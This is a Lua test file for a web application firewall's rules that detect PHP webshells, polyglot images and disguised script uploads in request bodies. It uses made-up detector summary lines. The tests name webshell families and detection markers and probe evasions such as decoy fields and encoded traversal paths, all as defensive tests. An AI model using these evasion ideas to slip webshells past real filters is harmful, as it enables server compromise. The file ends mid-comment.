-- Tests for cfm-edge's body facts in the WAF: the reader of $cfm_body_facts
-- (cfm_waf_detectors.parse_body_facts), rules 418 (rule_body_facts_past) and
-- 419 (rule_body_facts_disguise), logonly shadow from 2026-12-16 (419 blocks
-- since 2026-12-18, its ban held, late with the held rules), 420
-- (rule_body_facts_glued), and
-- the pre-filter measurement (cfm_waf.body_facts_prefilter_miss).
--
-- The lines are the module's own format (cfm-edge modules/cfm_body/src/lib.rs
-- Facts::summary, ngx_cfm's partial= / cut= / us=), with made-up names. The
-- first 418 shape is what rigel logged on 2026-12-16: a WordPress file-editor
-- save (urlencoded `newcontent`, PHP past 32 KB).

_G.ngx = {
  now           = function() return 1000 end,
  decode_base64 = function(_) return nil end,
  log           = function(_, _) end,
  ERR           = 0, WARN = 1, INFO = 2,
}

package.path = "configs/lua/?.lua;" .. package.path
local waf = require("cfm_waf")
local det = require("cfm_waf_detectors")

local fails = 0
local function check(cond, msg)
  if cond then return end
  fails = fails + 1
  io.stderr:write("FAIL: " .. msg .. "\n")
end

local P = det.parse_body_facts

-- ── The reader ───────────────────────────────────────────────────────────────
local EDITOR = "enc=ue bytes=105890 n=7 closed=0 past=1 f:nonce:-:-:text:10 " ..
  "f:newcontent:-:-:php:76243~av!php_tag+php_echo f:action:-:-:text:22 us=41"
do
  local f = P(EDITOR)
  check(f ~= nil, "editor line parses")
  check(f.enc == "ue" and f.past == true and f.partial == false and f.cut == false, "editor: header fields")
  check(#f.parts == 3, "editor: 3 parts (got " .. #f.parts .. ")")
  local p = f.parts[2]
  check(p.name == "newcontent" and p.file == false and p.class == "php" and p.size == 76243, "editor: newcontent part")
  check(p.av == true and p.mm == nil and p.hits.php_tag and p.hits.php_echo, "editor: ~av and the two markers")
  check(f.any_hit == true, "editor: any_hit")
  check(f.parts[1].ext == nil and f.parts[1].ct == nil and not f.parts[1].any_hit, "editor: a plain field")
end

local SHELL_JPG = "enc=mp bytes=2048 n=2 closed=1 past=0 f:a:-:-:text:4 " ..
  "F:file:.php:image/jpeg:jpeg:1800~mm~av!php_tag!name:php_echo us=12"
do
  local f = P(SHELL_JPG)
  local p = f.parts[2]
  check(p.file and p.ext == "php" and p.ct == "image/jpeg" and p.class == "jpeg", "multipart file part fields")
  check(p.mm and p.av and p.hits.php_tag and p.name_hits.php_echo, "~mm ~av, a marker and a name marker")
  check(not p.hits.php_echo, "the name marker is not a content marker")
end

do
  local f = P("partial=1 enc=mp bytes=900000 n=1 closed=0 past=0 F:up:.zip:application/zip:zip:899000+~av us=300")
  check(f and f.partial and f.parts[1].open and f.parts[1].av, "partial line, open part")
  -- a cut line drops its last, maybe half-written part
  local c = P("enc=ue bytes=5000000 n=900 closed=0 past=0 f:a:-:-:text:1 f:b:-:-:text:1 f:c:-:-:te cut=1 us=900")
  check(c and c.cut and #c.parts == 2, "cut line: an unreadable half token drops nothing (got " .. (c and #c.parts or -1) .. ")")
  -- a half part that still parses (size cut short, markers lost) is dropped
  local c2 = P("enc=mp bytes=5000000 n=900 closed=0 past=0 f:a:-:-:text:1 F:f:.jpg:image/jpeg:jpeg:29 cut=1 us=900")
  check(c2 and #c2.parts == 1 and c2.parts[1].name == "a", "cut line: a parsable half part is dropped")
  check(P("") == nil and P(nil) == nil and P("garbage here") == nil, "not reported: empty, nil, no enc=")
  check(P("enc=raw bytes=10 n=0 closed=0 past=0 us=1").any_hit == false, "a raw body without parts")
end

-- ── The detectors ────────────────────────────────────────────────────────────
check(det.detect_body_facts_past(P(EDITOR)) == "PAST_PHP_TAG_FIELD", "418: editor save PAST_PHP_TAG_FIELD")
check(det.detect_body_facts_past(P(EDITOR:gsub("past=1", "past=0"))) == nil, "418: past=0 is not past")

-- 418 never counts the short tag in a binary part (rigel, 2026-12-19 17:48:
-- a 5 MB listing JPEG blocked as PAST_PHP_SHORT_FILE), with or without pm=1
do
  local jpg = "enc=mp bytes=5010849 n=3 closed=1 past=1 pm=1 f:tlw_listing_upload_image:-:-:text:1 f:csrf_token:-:-:text:64 " ..
    "F:file:.jpg:image/jpeg:jpeg:5010379!php_short+past_php_short us=11239"
  check(det.detect_body_facts_past(P(jpg), "/website_is/listing-directory/seller/listings/products/index.php", "") == nil,
        "418: the rigel JPEG's chance short tag is no hit")
  check(det.detect_body_facts_past(P((jpg:gsub(" pm=1", ""):gsub("%+past_php_short", ""))), "/x.php", "") == nil,
        "418: the same without pm=1")
  for _, cls in ipairs({ "png", "gif", "pdf", "bin", "elf", "mp3" }) do
    check(det.detect_body_facts_past(P("enc=mp bytes=90000 n=1 closed=1 past=1 pm=1 F:f:.x:-:" .. cls .. ":89000!php_short+past_php_short us=3"), "/x.php", "")
          == nil, "418: php_short in " .. cls .. " is no hit")
  end
  -- the short tag still counts in text, and <?php in a binary part still does
  check(det.detect_body_facts_past(P("enc=mp bytes=90000 n=1 closed=1 past=1 pm=1 F:f:.txt:-:text:89000!php_short+past_php_short us=3"), "/x.php", "")
        == "PAST_PHP_SHORT_FILE", "418: php_short in a text file")
  check(det.detect_body_facts_past(P("enc=mp bytes=90000 n=1 closed=1 past=1 pm=1 F:f:.jpg:-:jpeg:89000!php_short+php_tag+past_php_tag us=3"), "/x.php", "")
        == "PAST_PHP_TAG_FILE", "418: <?php in a JPEG")
  check(det.detect_body_facts_past(P("enc=mp bytes=90000 n=1 closed=1 past=1 pm=1 F:f:.gif:-:gif:89000!php_echo+sg_get+past_php_echo us=3"), "/x.php", "")
        == "PAST_PHP_ECHO_FILE", "418: <?= next to a superglobal in a GIF")
end

-- cfm-edge #83 (2026-12-19): past_<marker> per part, pm=1 in the head
do
  local f = P("enc=ue bytes=40100 n=1 closed=0 past=1 pm=1 f:x:-:-:php:40090!php_tag+system+past_system us=3")
  local p = f.parts[1]
  check(f.pm == true and p.hits.php_tag and p.hits.system and not p.hits.past_system, "pm=1 read; past_ is not a marker")
  check(p.past.system and not p.past.php_tag, "past_system marks system only")
  check(P("enc=ue bytes=10 n=1 closed=0 past=0 f:x:-:-:text:5!php_tag us=3").pm == false, "no pm=1: false")
  -- 418 with pm=1: only what ended past the window counts
  check(det.detect_body_facts_past(f, "/index.php", "") == nil, "418 pm: an early <?php and a late system( is no hit")
  check(det.detect_body_facts_past(P("enc=ue bytes=40100 n=1 closed=0 past=1 pm=1 f:x:-:-:php:40090!php_tag+past_php_tag us=3"), "/index.php", "")
        == "PAST_PHP_TAG_FIELD", "418 pm: a <?php past the window")
  check(det.detect_body_facts_past(P("enc=ue bytes=40100 n=1 closed=0 past=1 pm=1 f:x:-:-:text:40090!eval+sg_get+past_sg_get us=3"), "/index.php", "")
        == "PAST_EVAL_SG_FIELD", "418 pm: a call and a superglobal, one past")
  check(det.detect_body_facts_past(P("enc=ue bytes=40100 n=2 closed=0 past=1 pm=1 f:x:-:-:text:40090!eval+sg_get f:y:-:-:text:9!b64_decode+past_b64_decode us=3"), "/index.php", "")
        == nil, "418 pm: a call and a superglobal both early is no hit")
  -- a file: the same rule, and it still blocks when its tag is past
  local file = "enc=mp bytes=90000 n=1 closed=1 past=1 pm=1 F:up:.txt:text/plain:text:89000!php_tag+past_php_tag us=3"
  check(det.detect_body_facts_past(P(file), "/index.php", "") == "PAST_PHP_TAG_FILE", "418 pm: a file's tag past the window")
  check(det.detect_body_facts_past(P((file:gsub("%+past_php_tag", ""))), "/index.php", "") == nil, "418 pm: a file's early tag, nothing past, is 402's")
  -- independent review: an opener ending just inside the window, what makes
  -- it PHP beyond (402 / 415 need the expression): a file still counts
  local straddle = "enc=mp bytes=40000 n=1 closed=1 past=1 pm=1 F:up:.txt:text/plain:text:39900!php_echo+sg_get+past_sg_get us=3"
  check(det.detect_body_facts_past(P(straddle), "/index.php", "") == "PAST_PHP_ECHO_FILE", "418 pm: <?= at the window's edge, $_GET past it")
  check(det.body_facts_past_enforced("PAST_PHP_ECHO_FILE"), "418 pm: the straddling file blocks")
  local short = "enc=mp bytes=40000 n=1 closed=1 past=1 pm=1 F:up:.txt:text/plain:text:39900!php_short+system+past_system us=3"
  check(det.detect_body_facts_past(P(short), "/index.php", "") == "PAST_PHP_SHORT_FILE", "418 pm: <? at the window's edge, a call past it")
  -- a past marker in ANOTHER part no longer makes a file's early tag count
  local other = "enc=mp bytes=90000 n=2 closed=1 past=1 pm=1 F:up:.txt:text/plain:text:100!php_tag f:z:-:-:text:89000!eval+past_eval us=3"
  check(det.detect_body_facts_past(P(other), "/index.php", "") == nil, "418 pm: another part's past marker is not this file's")
  -- the same straddle in a FIELD is no hit (fields need the marker itself past; logonly anyway)
  check(det.detect_body_facts_past(P((straddle:gsub("F:up:%.txt:text/plain", "f:up:-:-"))), "/index.php", "") == nil,
        "field straddle: the opener itself is not past (fields need it; logonly anyway)")
  -- without pm=1 (an older cfm-edge): the body-wide past=1, as before
  check(det.detect_body_facts_past(P("enc=ue bytes=40100 n=1 closed=0 past=1 f:x:-:-:php:40090!php_tag+system us=3"), "/index.php", "")
        == "PAST_PHP_TAG_FIELD", "418 without pm: as before")
  -- 419 reads the real markers only (past_ never stands in for one)
  check(det.detect_body_facts_disguise(P("enc=mp bytes=90000 n=1 closed=1 past=1 pm=1 F:f:.gif:image/gif:gif:89000!php_tag+past_php_tag us=3"))
        == "POLYGLOT", "419 with past_ entries")
end

-- 418's code editors (2026-12-19): PHP only in the field the editor on this
-- path saves is no hit; PHP anywhere else in the same body still is.
do
  local AJ = "/wp-admin/admin-ajax.php"
  check(det.detect_body_facts_past(P(EDITOR), AJ, "") == nil, "418: the WordPress file editor's save (newcontent on admin-ajax)")
  check(det.detect_body_facts_past(P(EDITOR), "/wp-admin/theme-editor.php", "file=x.php") == nil, "418: newcontent on theme-editor.php")
  check(det.detect_body_facts_past(P(EDITOR), "/wp-admin/plugin-editor.php", "") == nil, "418: newcontent on plugin-editor.php")
  check(det.detect_body_facts_past(P(EDITOR), "/WP-ADMIN/plugin-editor.php", "") == "PAST_PHP_TAG_FIELD", "418: the path is exact, case and all")
  check(det.detect_body_facts_past(P(EDITOR), "/xmlrpc.php", "") == "PAST_PHP_TAG_FIELD", "418: newcontent on another path counts")
  check(det.detect_body_facts_past(P(EDITOR), "/wp-admin/admin-ajax.php/x", "") == "PAST_PHP_TAG_FIELD", "418: a path past the script counts")
  check(det.detect_body_facts_past(P(EDITOR), nil, nil) == "PAST_PHP_TAG_FIELD", "418: without the path every part counts")
  -- a second field with PHP: that one is named
  local two = "enc=ue bytes=105990 n=3 closed=0 past=1 f:newcontent:-:-:php:76243~av!php_tag " ..
    "f:shell:-:-:text:90!php_short+system+sg_get f:action:-:-:text:22 us=41"
  check(det.detect_body_facts_past(P(two), AJ, "") == "PAST_PHP_SHORT_FIELD", "418: PHP in another field beside newcontent counts")
  -- the name as a file part, or in another case, is not the editor's field
  check(det.detect_body_facts_past(P("enc=mp bytes=90000 n=1 closed=1 past=1 F:newcontent:.txt:text/plain:text:89000!php_tag us=3"), AJ, "")
        == "PAST_PHP_TAG_FILE", "418: a FILE named newcontent counts")
  check(det.detect_body_facts_past(P((EDITOR:gsub("f:newcontent:", "f:NewContent:"))), AJ, "") == "PAST_PHP_TAG_FIELD",
        "418: NewContent is another PHP key")
  check(det.detect_body_facts_past(P((EDITOR:gsub("f:newcontent:", "f:newcontent_:"))), AJ, "") == "PAST_PHP_TAG_FIELD",
        "418: a longer name (newcontent_, what a sanitized byte becomes) counts")
  -- independent review (2026-12-19): incomplete facts, duplicates and the raw
  -- path all fail closed, so editor fields cannot be decoys
  check(det.detect_body_facts_past(P("enc=ue bytes=90000 n=300 closed=0 past=1 f:newcontent:-:-:php:80000!php_tag drop=250 hidden=1 us=9"), AJ, "")
        == "PAST_PHP_TAG_FIELD", "418: hidden= -> the editor field counts (a decoy pushing the shell out is not HIDDEN)")
  check(det.detect_body_facts_past(P((EDITOR:gsub(" us=41", " drop=3 hidden=0 us=41"))), AJ, "") == "PAST_PHP_TAG_FIELD",
        "418: drop= -> the editor field counts")
  check(det.detect_body_facts_past(P((EDITOR:gsub(" us=41", " f:z:-:-:te cut=1 us=41"))), AJ, "") == "PAST_PHP_TAG_FIELD",
        "418: cut= -> the editor field counts")
  local dup = "enc=ue bytes=105990 n=3 closed=0 past=1 f:newcontent:-:-:php:76243!php_tag f:newcontent:-:-:php:90!php_tag f:action:-:-:text:22 us=41"
  check(det.detect_body_facts_past(P(dup), AJ, "") == "PAST_PHP_TAG_FIELD", "418: newcontent twice counts")
  check(det.detect_body_facts_past(P((EDITOR:gsub("f:newcontent:", "f:newcontent[]:"))), AJ, "") == "PAST_PHP_TAG_FIELD",
        "418: newcontent[] is another key")
  check(det.detect_body_facts_past(P("enc=mp bytes=90000 n=1 closed=1 past=1 f:newcontent:-:-:php:89000!php_tag us=3"), AJ, "") == nil,
        "418: a multipart field newcontent is the editor's too")
  for _, raw in ipairs({ "/wp-admin/admin%2Dajax.php", "/x/up.php/..%2f..%2fwp-admin/admin-ajax.php",
                         "/x/up.php/../../wp-admin/admin-ajax.php", "//wp-admin/admin-ajax.php", "/wp-admin/./admin-ajax.php" }) do
    check(det.detect_body_facts_past(P(EDITOR), raw, "") == "PAST_PHP_TAG_FIELD", "418: raw path " .. raw .. " is not the editor's")
  end
  check(det.detect_body_facts_past(P(EDITOR), AJ .. "?action=edit-theme-plugin-file", "action=edit-theme-plugin-file") == nil,
        "418: the raw path is taken before the query")

  -- WPCode: its two snippet fields, on admin.php?page=wpcode-snippet-manager
  local WPC = "enc=ue bytes=36261 n=4 closed=0 past=1 f:wpcode_snippet_title:-:-:text:77 " ..
    "f:wpcode_snippet_code:-:-:text:9147!php_tag f:wpcode_snippet_text:-:-:text:8705!php_tag f:id:-:-:text:5 us=559"
  local AD = "/wp-admin/admin.php"
  check(det.detect_body_facts_past(P(WPC), AD, "page=wpcode-snippet-manager&snippet_id=1") == nil, "418: a WPCode snippet save")
  check(det.detect_body_facts_past(P(WPC), AD, "snippet_id=1&page=wpcode-snippet-manager") == nil, "418: page= not first")
  check(det.detect_body_facts_past(P(WPC), AD, "page=wpcode-snippet-managerx") == "PAST_PHP_TAG_FIELD", "418: another page")
  check(det.detect_body_facts_past(P(WPC), AD, "xpage=wpcode-snippet-manager") == "PAST_PHP_TAG_FIELD", "418: page= inside another parameter")
  check(det.detect_body_facts_past(P(WPC), AD, "") == "PAST_PHP_TAG_FIELD", "418: admin.php without page=")
  check(det.detect_body_facts_past(P(WPC), AD, "page=wpcode-snippet-manager&page=other") == "PAST_PHP_TAG_FIELD", "418: page= twice (PHP keeps the last)")
  check(det.detect_body_facts_past(P(WPC), AD, "page=wpcode-snippet-manager&pa%67e=other") == "PAST_PHP_TAG_FIELD", "418: an encoded query")
  check(det.detect_body_facts_past(P(WPC), AD, "page[]=wpcode-snippet-manager") == "PAST_PHP_TAG_FIELD", "418: page[] is an array")
  check(det.detect_body_facts_past(P(WPC), AD, "page=wpcode-snippet-manager&page[]=x") == "PAST_PHP_TAG_FIELD", "418: a later page[] makes it an array")
  check(det.detect_body_facts_past(P(WPC), AD, "page=other&page=wpcode-snippet-manager") == "PAST_PHP_TAG_FIELD", "418: page= twice counts, whichever comes last")
  check(det.detect_body_facts_past(P(WPC), AD, "PAGE=wpcode-snippet-manager") == "PAST_PHP_TAG_FIELD", "418: PAGE is another key")
  check(det.detect_body_facts_past(P(WPC), AJ, "page=wpcode-snippet-manager") == "PAST_PHP_TAG_FIELD", "418: WPCode's fields on admin-ajax")
  check(det.detect_body_facts_past(P(EDITOR), AD, "page=wpcode-snippet-manager") == "PAST_PHP_TAG_FIELD", "418: newcontent on WPCode's screen")
end
check(det.detect_body_facts_past(P("enc=ue bytes=40000 n=1 closed=0 past=1 f:q:-:-:text:39990!union_select us=3")) == nil,
      "418: an SQL marker is not a PHP one")
-- narrowed 2026-12-16: a call counts only next to a request superglobal
check(det.detect_body_facts_past(P("enc=mp bytes=90000 n=1 closed=1 past=1 F:f:.txt:text/plain:text:89000!system us=3"))
      == nil, "418: a bare call in a file is not enough")
check(det.detect_body_facts_past(P("enc=mp bytes=90000 n=1 closed=1 past=1 F:f:.txt:text/plain:text:89000!system+sg_get us=3"))
      == "PAST_SYSTEM_SG_FILE", "418: a call next to a superglobal, in a file")
check(det.detect_body_facts_past(P("enc=ue bytes=40050 n=2 closed=0 past=1 f:x:-:-:text:23!php_short+system+sg_get us=3"))
      == "PAST_PHP_SHORT_FIELD", "418: the short open tag")
check(det.detect_body_facts_past(P("enc=ue bytes=40050 n=2 closed=0 past=1 f:x:-:-:text:33!php_short+sg_get+sg_post us=3"))
      == "PAST_PHP_SHORT_FIELD", "418: a shell with no function name")
check(det.detect_body_facts_past(P("enc=ue bytes=40050 n=2 closed=0 past=1 f:x:-:-:text:25!eval us=3")) == nil,
      "418: an article naming eval( is not PHP")
check(det.detect_body_facts_past(P("enc=ue bytes=40050 n=2 closed=0 past=1 f:x:-:-:text:25!sg_get us=3")) == nil,
      "418: a superglobal alone is not PHP")
check(det.detect_body_facts_past(P("enc=ue bytes=40050 n=2 closed=0 past=1 f:x:-:-:text:25!ws_b374k us=3"))
      == "PAST_WS_B374K_FIELD", "418: a webshell's name")
-- php_short is not a polyglot marker (a chance `<? $` in compressed bytes)
check(det.detect_body_facts_disguise(P("enc=mp bytes=3000 n=1 closed=1 past=0 F:f:.jpg:image/jpeg:jpeg:2900!php_short us=3"))
      == nil, "419: php_short alone in an image is not a POLYGLOT")
-- `<?=` in a binary part is no evidence (2026-12-17 replay: WordPress media
-- uploads and an app's binary deploy upload, never an attack).
-- cfm-edge scans a form field that starts like an archive (2026-12-22)
for _, class in ipairs({ "zip", "gzip", "bzip2", "xz", "rar", "7z" }) do
  local line = "enc=mp bytes=1536000 n=1 closed=1 past=1 pm=1 f:d:-:-:" .. class .. ":1535000~av!php_echo"
  check(det.detect_body_facts_past(P(line .. "+past_php_echo us=3")) == nil, class .. " field: a lone <?= is chance bytes")
  check(det.detect_body_facts_past(P(line .. "+sg_get+past_php_echo+past_sg_get us=3")) ~= nil, class .. " field: next to a superglobal it counts")
end
do -- a file under a script's name, with a zip's first bytes: still a block
  local tag = det.detect_body_facts_past(P("enc=mp bytes=40200 n=1 closed=1 past=1 pm=1 F:f:.jpg:image/jpeg:zip:40027~mm~av!php_short+system+sg_get+past_php_short+past_system+past_sg_get us=3"))
  check(tag == "PAST_PHP_SHORT_FILE" and det.body_facts_past_enforced(tag), "a zip-looking shell.php.jpg keeps its block (" .. tostring(tag) .. ")")
end
check(det.detect_body_facts_past(P("enc=raw bytes=1536000 n=1 closed=0 past=1 f:-:-:-:bin:1536000~av!php_echo us=3")) == nil,
      "418: <?= in a binary raw body is not PHP")
check(det.detect_body_facts_past(P("enc=mp bytes=3073103 n=1 closed=1 past=1 F:async-upload:.jpg:image/jpeg:jpeg:3072000!php_echo us=3")) == nil,
      "418: <?= in a JPEG is not PHP")
check(det.detect_body_facts_past(P("enc=mp bytes=3073103 n=1 closed=1 past=1 F:a:.jpg:image/jpeg:jpeg:3072000!php_echo+php_tag us=3"))
      == "PAST_PHP_TAG_FILE", "418: <?php in a JPEG still is")
check(det.detect_body_facts_past(P("enc=ue bytes=40050 n=2 closed=0 past=1 f:x:-:-:text:25!php_echo us=3"))
      == "PAST_PHP_ECHO_FIELD", "418: <?= in a text field still is")
check(det.detect_body_facts_disguise(P("enc=mp bytes=95251 n=2 closed=1 past=0 F:file:.webp:image/webp:webp:94926!php_echo us=3")) == nil,
      "419: <?= alone in a WebP is not a POLYGLOT")
check(det.detect_body_facts_disguise(P("enc=mp bytes=3000 n=1 closed=1 past=0 F:f:.png:image/png:png:2900!php_echo_pct us=3")) == nil,
      "419: the encoded <?= alone in a PNG is not a POLYGLOT")
check(det.detect_body_facts_disguise(P("enc=mp bytes=12063 n=1 closed=1 past=0 F:upload:-:image/png:png:11887!php_tag+sg_files+move_upload us=3"))
      == "POLYGLOT", "419: a PNG with <?php and move_uploaded_file is (DedeCMS, rigel 2026-12-17)")
check(det.detect_body_facts_disguise(P("enc=mp bytes=3000 n=1 closed=1 past=0 F:f:.gif:image/gif:gif:2900!php_echo+system us=3"))
      == "POLYGLOT", "419: <?= next to a call in a GIF still is")
check(det.detect_body_facts_disguise(P("enc=mp bytes=90000 n=1 closed=1 past=1 F:f:.gif:image/gif:gif:89000!php_echo+sg_get us=3"))
      == "POLYGLOT", "419: <?=`$_GET[c]` in a GIF past 32 KB still is (the superglobal)")
check(det.detect_body_facts_past(P("enc=mp bytes=90000 n=1 closed=1 past=1 F:f:.gif:image/gif:gif:89000!php_echo+sg_get us=3"))
      == "PAST_PHP_ECHO_FILE", "418: <?=`$_GET[c]` in a GIF past 32 KB still is")
check(det.detect_body_facts_past(P("enc=raw bytes=1536000 n=1 closed=0 past=1 f:-:-:-:bin:1536000!php_echo+system+sg_get us=3"))
      == "PAST_PHP_ECHO_FIELD", "418: <?= with a call and a superglobal in binary bytes still is")
-- A control byte up front makes a part `bin`: a lone <?= there is no evidence,
-- the shell's superglobal still is.
check(det.detect_body_facts_past(P("enc=raw bytes=40100 n=1 closed=0 past=1 f:-:-:-:bin:40100!php_echo+sg_post us=3"))
      == "PAST_PHP_ECHO_FIELD", "418: a bin body with <?= and $_POST still is")
check(det.detect_body_facts_past(P("enc=mp bytes=90000 n=1 closed=1 past=1 F:f:.so:application/octet-stream:elf:89000!php_echo us=3")) == nil,
      "418: a lone <?= in an ELF is not PHP")
check(det.detect_body_facts_past(nil) == nil, "418: not reported")

check(det.detect_body_facts_disguise(P(SHELL_JPG)) == "DISGUISE", "419: shell.php as image/jpeg is a DISGUISE")
-- A call alone is no evidence in a binary part (2026-12-17 review): a PDF's own
-- JavaScript says eval(, a document can quote system( in its text.
for _, m in ipairs({ "eval", "system", "gzinflate", "fput_contents" }) do
  for _, cls in ipairs({ "pdf", "ole", "rtf", "png" }) do
    check(det.detect_body_facts_disguise(P("enc=mp bytes=90000 n=1 closed=1 past=1 F:f:.x:-:" .. cls .. ":89000!" .. m .. " us=3"))
          == nil, "419: " .. m .. " alone in a " .. cls .. " is not a POLYGLOT")
  end
end
check(det.detect_body_facts_disguise(P("enc=mp bytes=90000 n=1 closed=1 past=1 F:f:.pdf:application/pdf:pdf:89000!system+sg_get us=3"))
      == "POLYGLOT", "419: a call next to a superglobal in a PDF is")
check(det.detect_body_facts_disguise(P("enc=mp bytes=90000 n=1 closed=1 past=1 F:f:.jpg:image/jpeg:jpeg:89000!ws_c99 us=3"))
      == "POLYGLOT", "419: a webshell's name in a JPEG is")
check(det.detect_body_facts_disguise(P("enc=mp bytes=3000 n=1 closed=1 past=0 F:f:.jpg:image/jpeg:jpeg:2900!php_tag us=3"))
      == "POLYGLOT", "419: a JPEG with <?php is a POLYGLOT")
-- every binary class name the module prints (magic.rs Class::name) is read
for _, cls in ipairs({ "jpeg", "png", "gif", "webp", "tiff", "ico", "pdf", "heif_mp4", "riff", "mkv", "mp3", "ogg", "flac" }) do
  check(det.detect_body_facts_disguise(P("enc=mp bytes=3000 n=1 closed=1 past=0 F:f:.x:-:" .. cls .. ":2900!php_tag us=3"))
        == "POLYGLOT", "419: a " .. cls .. " with <?php is a POLYGLOT")
end
check(det.detect_body_facts_disguise(P("enc=mp bytes=3000 n=1 closed=1 past=0 F:f:.jpg:image/jpeg:jpeg:2900 us=3")) == nil,
      "419: a clean JPEG")
check(det.detect_body_facts_disguise(P("enc=mp bytes=3000 n=1 closed=1 past=0 F:f:.jpg:image/jpeg:png:2900~mm us=3")) == nil,
      "419: an image named as another image is not a script disguise")
check(det.detect_body_facts_disguise(P("enc=mp bytes=3000 n=1 closed=1 past=0 f:f:-:-:php:2900~mm!php_tag us=3")) == nil,
      "419: a field is not an uploaded file")
check(det.detect_body_facts_disguise(P("enc=mp bytes=3000 n=1 closed=1 past=0 F:f:.zip:application/zip:zip:2900!php_tag us=3"))
      == nil, "419: an archive is ClamAV's, not 419's")
check(det.detect_body_facts_disguise(P("enc=mp bytes=3000 n=1 closed=1 past=0 F:f:.pdf:application/pdf:pdf:2900!union_select us=3"))
      == nil, "419: a PDF with SQL text is not PHP")

-- ── drop= / hidden= (cfm-edge #68): incomplete facts ───────────────────────
do
  local f = P("enc=ue bytes=90000 n=300 closed=0 past=1 f:a:-:-:text:1 drop=250 hidden=1 us=9")
  check(f.drop == 250 and f.hidden == 1 and f.incomplete == true and f.cut == false, "drop / hidden read, incomplete")
  check(#f.parts == 1, "drop= / hidden= are not parts")
  check(det.detect_body_facts_past(f) == "HIDDEN", "418: past=1 and a hidden part is HIDDEN")
  local g = P("enc=ue bytes=90000 n=300 closed=0 past=0 f:a:-:-:text:1 drop=250 hidden=1 us=9")
  check(det.detect_body_facts_past(g) == nil, "418: hidden without past=1: the Lua rules read those bytes")
  local h = P("enc=ue bytes=90000 n=300 closed=0 past=1 f:a:-:-:text:1 drop=250 hidden=0 us=9")
  check(h.incomplete == false and det.detect_body_facts_past(h) == nil, "418: plain parts dropped only: nothing")
  local v = P("enc=ue bytes=90000 n=300 closed=0 past=1 f:x:-:-:text:25!php_tag drop=250 hidden=3 us=9")
  check(det.detect_body_facts_past(v) == "PAST_PHP_TAG_FIELD", "418: a visible part names the hit before HIDDEN")
  local old = P("enc=ue bytes=9000 n=200 closed=0 past=0 f:a:-:-:text:1 f:b:-:-:te cut=1 us=9")
  check(old.hidden == 0 and old.drop == 0 and old.incomplete == true, "an older edge's cut line: incomplete, hidden 0")
  local plain = P("enc=ue bytes=10 n=1 closed=0 past=0 f:x:-:-:text:5 us=3")
  check(plain.incomplete == false and plain.hidden == 0, "a whole line: complete")
  check(det.detect_body_facts_disguise(f) == nil, "419: HIDDEN is 418's, never 419's")
  check(waf.body_facts_prefilter_miss(f, { { waf_rule_id = 402 } }) == nil, "miss: hidden facts say nothing")
end

-- ── The rules in waf.check ───────────────────────────────────────────────────
check(waf.get_config().rule_body_facts_past == "block", "418 ships block (2026-12-19)")
-- 418 enforces a PHP-context tag only
for tag, want in pairs({
  PAST_PHP_TAG_FILE = true, PAST_PHP_SHORT_FILE = true, PAST_PHP_ECHO_FILE = true,
  PAST_PHP_TAG_PCT_FILE = true, PAST_WS_C99_FILE = true,
  PAST_PHP_TAG_FIELD = false, PAST_WS_C99_FIELD = false,
  PAST_EVAL_SG_FIELD = false, PAST_SYSTEM_SG_FILE = false, HIDDEN = false,
}) do
  check(det.body_facts_past_enforced(tag) == want, "418 enforced(" .. tag .. ") == " .. tostring(want))
end
check(det.body_facts_past_enforced(nil) == false and det.body_facts_past_enforced("X") == false, "418 enforced: nothing else")
check(waf.get_config().rule_body_facts_disguise == "block", "419 ships block (2026-12-18)")

local function req(line, uri, body)
  return { uri = uri or "/wp-admin/admin-ajax.php", args = "", method = "POST",
           raw_uri = uri or "/wp-admin/admin-ajax.php", host = "example.test", ip = "192.0.2.10",
           headers = { host = "example.test", ["content-type"] = "application/x-www-form-urlencoded",
                       ["user-agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Firefox/140.0" },
           body = body or "a=1&b=2", cookie = "", body_facts = line and P(line) or nil }
end
local function rule_hit(c, rid)
  local _, _, _, _, hits = waf.check(c)
  for _, h in ipairs(hits or {}) do
    if h.waf_rule_id == rid then return h end
  end
  return nil
end

do
  -- PHP context in a FILE blocks; in a FIELD it is logged (the facts' past
  -- is the body's, not the marker's: an early <?php in a long post counts)
  local FILEPHP = "enc=mp bytes=90000 n=2 closed=1 past=1 f:t:-:-:text:4 F:up:.txt:text/plain:text:89000!php_tag us=3"
  local h = rule_hit(req(FILEPHP, "/index.php"), 418)
  check(h and h.action == "block" and h.reason == "WAF_PHP_WEBSHELL_BODY:FACTS_PAST_PHP_TAG_FILE",
        "check: 418 blocks PHP context in a file (got " .. tostring(h and h.action) .. " " .. tostring(h and h.reason) .. ")")
  local hit, reason, _, action, _, rid = waf.check(req(FILEPHP, "/index.php"))
  check(hit == true and action == "block" and rid == 418, "check: 418 alone blocks as the headline (got "
        .. tostring(reason) .. " " .. tostring(rid) .. ")")
  local hf = rule_hit(req(EDITOR, "/index.php"), 418)
  check(hf and hf.action == "logonly" and hf.reason == "WAF_PHP_WEBSHELL_BODY:FACTS_PAST_PHP_TAG_FIELD",
        "check: 418 logs PHP context in a field (got " .. tostring(hf and hf.action) .. ")")
  -- a decoy field in front of the shell file: the file's tag wins
  local decoy = "enc=mp bytes=90000 n=3 closed=1 past=1 f:x:-:-:text:20!eval+sg_get f:y:-:-:text:20!php_tag " ..
    "F:up:.txt:text/plain:text:89000!php_tag us=3"
  check(det.detect_body_facts_past(P(decoy), "/index.php", "") == "PAST_PHP_TAG_FILE", "418: decoys in front never hide the file")
  local hd2 = rule_hit(req(decoy, "/index.php"), 418)
  check(hd2 and hd2.action == "block", "check: decoy fields in front still block")
  -- a call next to a superglobal, and HIDDEN, stay logonly
  local sg = "enc=ue bytes=40060 n=2 closed=0 past=1 f:pad:-:-:text:40000 f:x:-:-:text:25!eval+sg_get us=3"
  local hs = rule_hit(req(sg, "/index.php"), 418)
  check(hs and hs.action == "logonly" and hs.reason == "WAF_PHP_WEBSHELL_BODY:FACTS_PAST_EVAL_SG_FIELD",
        "check: 418 _SG_ stays logonly (got " .. tostring(hs and hs.action) .. ")")
  local _, _, _, sga = waf.check(req(sg, "/index.php"))
  check(sga ~= "block", "check: an _SG_ hit never blocks")
  local hd = rule_hit(req("enc=ue bytes=90000 n=300 closed=0 past=1 f:a:-:-:text:1 drop=250 hidden=1 us=9", "/index.php"), 418)
  check(hd and hd.action == "logonly" and hd.reason == "WAF_PHP_WEBSHELL_BODY:FACTS_HIDDEN", "check: 418 HIDDEN stays logonly")
  -- 415 through the whole check (2026-12-19): a PDF's chance short tag on
  -- Roundcube's attachment upload is no hit; the same PDF elsewhere is
